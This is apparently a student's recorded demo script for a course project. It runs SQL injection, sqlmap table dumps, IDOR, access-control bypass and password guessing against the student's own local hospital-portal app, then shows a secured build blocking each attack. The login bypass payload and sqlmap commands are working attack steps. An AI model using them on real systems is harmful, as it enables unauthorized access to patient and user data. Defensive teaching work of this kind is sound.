#!/bin/bash
# Recorded practical part - Nile Care Hospital portal (Cybersecurity Basics, Option 2)
# Everything runs against 127.0.0.1 only.
V=http://127.0.0.1:5000        # vulnerable build
S=http://127.0.0.1:5002        # secured build (plain HTTP for the demo)
TOOLS=/downloads/cyberproject/tools
LINE="--------------------------------------------------------------------"

banner(){ echo; echo "===================================================================="; echo "$*"; echo "===================================================================="; }
cmd(){ echo; echo "\$ $*"; }
pause(){ sleep 0.6; }

banner "CYBERSECURITY BASICS - OPTION 2 - SECURE WEB APPLICATION"
echo "Target : Nile Care Hospital patient appointments portal (Flask + SQLite)"
echo "Scope  : our own application, 127.0.0.1 only"
echo "Part 1 : attacks on the VULNERABLE build   ($V)"
echo "Part 2 : the same attacks against the SECURED build ($S)"
pause

banner "PART 1.1 - SQL INJECTION IN THE LOGIN FORM (manual)"
cmd "curl -d \"username=admin' -- &password=whatever\" $V/login"
curl -s -o /dev/null -w "HTTP %{http_code}  ->  %{redirect_url}\n" -d "username=admin' -- &password=whatever" $V/login
echo "The password was never checked: the quote closed the string and -- commented"
echo "out the rest of the query. We are signed in as the administrator."
pause

banner "PART 1.2 - SQL INJECTION IN THE DOCTOR SEARCH (sqlmap)"
cmd "sqlmap -u \"$V/search?q=cardio\" --dbms=sqlite --dump -T users"
cd $TOOLS
timeout 120 python3 sqlmap/sqlmap.py -u "$V/search?q=cardio" --dbms=sqlite --batch --flush-session --threads=4 --dump -T users 2>&1 | grep -v "current status" | tail -22
cd /downloads/cyberproject/recording
pause

banner "PART 1.3 - IDOR: CHANGE THE ID IN THE URL"
cmd "sign in as patient omar, then open /appointment/3 (Sara's record)"
curl -s -c /tmp/demo.txt -d "username=omar&password=Patient@2026" $V/login -o /dev/null
curl -s -b /tmp/demo.txt $V/appointment/3 | grep -oE "Sara Hassan|sara.hassan@example.com|Knee pain after running" | sed 's/^/  leaked: /'
pause

banner "PART 1.4 - BROKEN ACCESS CONTROL: PATIENT OPENS A STAFF PAGE"
cmd "curl -b omar.cookie $V/admin/appointments"
curl -s -b /tmp/demo.txt -o /dev/null -w "HTTP %{http_code}  (200 = the patient reads every appointment in the hospital)\n" $V/admin/appointments
pause

banner "PART 1.5 - NO LOCKOUT: PASSWORD GUESSING"
for p in Winter2026 Summer2026 qwerty123 Admin1234 NileCare1 doctor123 letmein99 password1; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -d "username=admin&password=$p" $V/login)
  echo "  attempt with '$p' -> HTTP $code"
done
echo "Eight wrong passwords, no lockout, no delay, no alert."
pause

banner "PART 2 - THE SAME ATTACKS AGAINST THE SECURED BUILD"
echo "Secured build: parameterized SQL, bcrypt, role + ownership checks,"
echo "CSRF tokens, lockout, secure cookies, HTTPS, security headers."
pause

get_token(){ curl -s -c "$1" "$S/login" | grep -o 'name="csrf_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"//'; }

banner "PART 2.1 - THE SAME SQL INJECTION IN THE LOGIN"
TOK=$(get_token /tmp/demo2.txt)
cmd "curl -d \"csrf_token=\$TOKEN&username=admin' -- &password=x\" $S/login"
curl -s -b /tmp/demo2.txt -o /tmp/demo_out.html -w "HTTP %{http_code}  " -d "csrf_token=$TOK&username=admin' -- &password=x" $S/login
grep -o "Invalid username or password" /tmp/demo_out.html
pause

banner "PART 2.2 - sqlmap AGAINST THE SECURED SEARCH"
cmd "sqlmap -u \"$S/search?q=cardio\" --dbms=sqlite --batch"
cd $TOOLS
timeout 100 python3 sqlmap/sqlmap.py -u "$S/search?q=cardio" --dbms=sqlite --batch --flush-session 2>&1 | grep -v "current status" | grep -iE "not injectable|all tested parameters|injectable|does not seem" | head -4
cd /downloads/cyberproject/recording
pause

banner "PART 2.3 - IDOR AND ACCESS CONTROL ARE BLOCKED"
TOK2=$(get_token /tmp/demo3.txt)
curl -s -b /tmp/demo3.txt -c /tmp/demo3.txt -d "csrf_token=$TOK2&username=omar&password=Patient@2026" $S/login -o /dev/null
cmd "curl -b omar.cookie $S/appointment/3"
curl -s -b /tmp/demo3.txt -o /dev/null -w "  appointment/3 -> HTTP %{http_code}  (403 = not your record)\n" $S/appointment/3
curl -s -b /tmp/demo3.txt -o /dev/null -w "  admin/appointments -> HTTP %{http_code}  (403 = staff only)\n" $S/admin/appointments
cmd "POST /book without the CSRF token"
curl -s -b /tmp/demo3.txt -o /dev/null -w "  -> HTTP %{http_code}  (400 = request rejected)\n" -d "department=Cardiology&doctor=x&appt_date=2026-12-20&appt_time=10:00&reason=x" $S/book
pause

banner "PART 2.4 - LOCKOUT AFTER FIVE FAILED ATTEMPTS"
for p in Winter2026 Summer2026 qwerty123 Admin1234 NileCare1; do
  T=$(get_token /tmp/demo4.txt)
  code=$(curl -s -b /tmp/demo4.txt -o /dev/null -w "%{http_code}" -d "csrf_token=$T&username=admin&password=$p" $S/login)
  echo "  attempt with '$p' -> HTTP $code"
done
T=$(get_token /tmp/demo4.txt)
code=$(curl -s -b /tmp/demo4.txt -o /dev/null -w "%{http_code}" -d "csrf_token=$T&username=admin&password=another" $S/login)
echo "  sixth attempt -> HTTP $code  (429 = account locked for 15 minutes)"
pause

banner "DONE"
echo "Evidence files: evidence/sqlmap, evidence/scanner (ZAP before/after),"
echo "evidence/interception (raw requests captured through ZAP)."
